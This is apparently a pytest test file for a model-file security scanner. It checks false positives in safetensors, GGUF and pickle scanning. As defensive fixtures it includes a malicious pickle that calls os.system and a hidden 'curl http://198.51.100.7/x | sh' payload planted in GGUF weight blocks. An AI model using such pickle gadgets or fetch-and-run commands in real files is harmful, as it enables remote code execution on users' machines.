"""False positives seen in a real scan of a DGX Spark's Ollama and Hugging Face folders."""

import json
import os
import pickle
import struct

import pytest

from modelsentry import Options, scan_file
from modelsentry import _fixtures as fx
from modelsentry.core import MAX_SAME_FINDING

np = pytest.importorskip("numpy")
O = Options()


def titles(rep):
    return [f.title for f in rep.findings]


def _safetensors(path, n_tensors=40, each=4096, cut=None, trailing=b""):
    rng = np.random.default_rng(3)
    hdr, data = {}, b""
    for i in range(n_tensors):
        raw = rng.normal(0, 0.02, each // 2).astype(np.float16).tobytes()
        hdr[f"layers.{i}.weight"] = {"dtype": "F16", "shape": [each // 2], "data_offsets": [len(data), len(data) + each]}
        data += raw
    h = json.dumps(hdr).encode()
    h += b" " * (-len(h) % 8)
    blob = struct.pack("<Q", len(h)) + h + data + trailing
    with open(path, "wb") as fh:
        fh.write(blob if cut is None else blob[: len(blob) - cut])
    return str(path)


def test_unfinished_safetensors_download_is_incomplete_not_unsafe(tmp_path):
    rep = scan_file(_safetensors(tmp_path / "abc123.incomplete", cut=100_000), O)
    assert rep.format == "safetensors" and rep.verdict == "INCOMPLETE"
    assert titles(rep) == ["File is not complete"] and ".incomplete" in rep.findings[0].detail
    assert rep.checks["st.layout"].status == "partial" and "Finish or repeat the download" in rep.checks["st.layout"].note
    assert rep.info["complete"].startswith("no: ")
    # A complete file with bytes added after the tensors is still caught.
    assert "Data after the last tensor" in titles(scan_file(_safetensors(tmp_path / "t.safetensors", trailing=b"MZ" * 50), O))
    assert scan_file(_safetensors(tmp_path / "ok.safetensors"), O).verdict == "PASS"


def test_unfinished_gguf_download_is_one_note_not_one_finding_per_tensor(tmp_path):
    tensors = [(f"blk.{i}.w", (1024,), 0, os.urandom(4096)) for i in range(60)]
    data = open(fx.build_gguf(tmp_path / "m.gguf", tensors=tensors), "rb").read()
    part = tmp_path / "m.gguf.incomplete"
    part.write_bytes(data[: len(data) // 3])
    rep = scan_file(str(part), O)
    assert rep.verdict == "INCOMPLETE" and titles(rep).count("File is not complete") == 1
    assert not [f for f in rep.findings if f.severity != "info"]
    assert "cut off or missing" in rep.findings[0].detail


def test_repeated_findings_are_capped_and_counted(tmp_path):
    hdr = {f"t{i}": {"dtype": "F32", "shape": [3], "data_offsets": [0, 8]} for i in range(400)}  # 8 bytes for 3 floats
    h = json.dumps(hdr).encode()
    p = tmp_path / "bad.safetensors"
    p.write_bytes(struct.pack("<Q", len(h)) + h + b"\0" * 8)
    rep = scan_file(str(p), O)
    assert titles(rep).count("Inconsistent tensor entry") == MAX_SAME_FINDING
    assert f"{400 - MAX_SAME_FINDING:,} more medium finding(s)" in rep.checks["st.layout"].note
    assert rep.verdict == "REVIEW"


def test_raw_weights_named_bin_are_not_read_as_a_pickle(tmp_path):
    raw = tmp_path / "model.bin"  # bytes that happen to read as two harmless opcodes and a STOP
    raw.write_bytes(b"N0." + os.urandom(2 << 20))
    rep = scan_file(str(raw), O)
    assert rep.format == "unknown" and rep.verdict == "UNSUPPORTED" and "not a pickle" in rep.info["note"]
    small = tmp_path / "small.bin"
    small.write_bytes(pickle.dumps({"a": 1}, protocol=0))
    assert scan_file(str(small), O).format == "pickle"
    evil = tmp_path / "evil.bin"  # an import makes it a pickle whatever follows
    evil.write_bytes(b"cos\nsystem\n(S'id'\ntR." + os.urandom(2 << 20))
    rep = scan_file(str(evil), O)
    assert rep.format == "pickle" and rep.verdict == "UNSAFE"


def _q4k(n_blocks, dead, fill):
    """Q4_K blocks (144 bytes: d, dmin, 12 scale bytes, 128 value bytes). `dead` blocks get a zero scale."""
    rng = np.random.default_rng(7)
    arr = rng.integers(0, 256, (n_blocks, 144), dtype=np.uint8)
    arr[:, 0:4] = (0x12, 0x34, 0x12, 0x34)
    for i in dead:
        arr[i, 0:4] = 0
        if fill == "repeat":
            arr[i, 16:144] = arr[i - 1, 16:144]
    return arr


def test_zero_scale_blocks_that_repeat_their_predecessor_are_not_flagged(tmp_path):
    n = 2048
    dead = [i for i in range(1, n) if i % 2]  # 1,023 blocks, about 147 KB: enough for the entropy test
    repeat = fx.build_gguf(tmp_path / "r.gguf", tensors=[("blk.0.w", (n * 256,), 12, _q4k(n, dead, "repeat").tobytes())])
    rep = scan_file(repeat, O)
    assert rep.verdict == "PASS", titles(rep)
    assert titles(rep).count("Leftover bytes in unused weight blocks") == 1
    assert rep.info["unused weight blocks that repeat the block before them"] == len(dead)
    note = next(f for f in rep.findings if f.title.startswith("Leftover")).detail
    assert "blk.0.w (Q4_K)" in note and "carry no information" in note
    # The same blocks filled with random bytes are not explained by the quantiser and stay flagged.
    rand = fx.build_gguf(tmp_path / "x.gguf", tensors=[("blk.0.w", (n * 256,), 12, _q4k(n, dead, "random").tobytes())])
    rep = scan_file(rand, O)
    assert rep.verdict == "REVIEW" and "Unused weight blocks hold encrypted-looking data" in titles(rep)
    assert rep.info["unused weight blocks that repeat the block before them"] == 0
    # A payload in the scale bytes of repeating blocks, which stay free, is still found.
    arr = _q4k(n, dead, "repeat")
    msg = b"curl http://198.51.100.7/x | sh  # this text is hidden in the scale bytes of unused blocks. "
    for k, i in enumerate(dead[:40]):
        arr[i, 4:16] = np.frombuffer(msg[(k * 12) % 84:(k * 12) % 84 + 12].ljust(12), dtype=np.uint8)
    rep = scan_file(fx.build_gguf(tmp_path / "s.gguf", tensors=[("blk.0.w", (n * 256,), 12, arr.tobytes())]), O)
    assert "Readable text hidden inside weight blocks" in titles(rep) and rep.verdict == "UNSAFE"
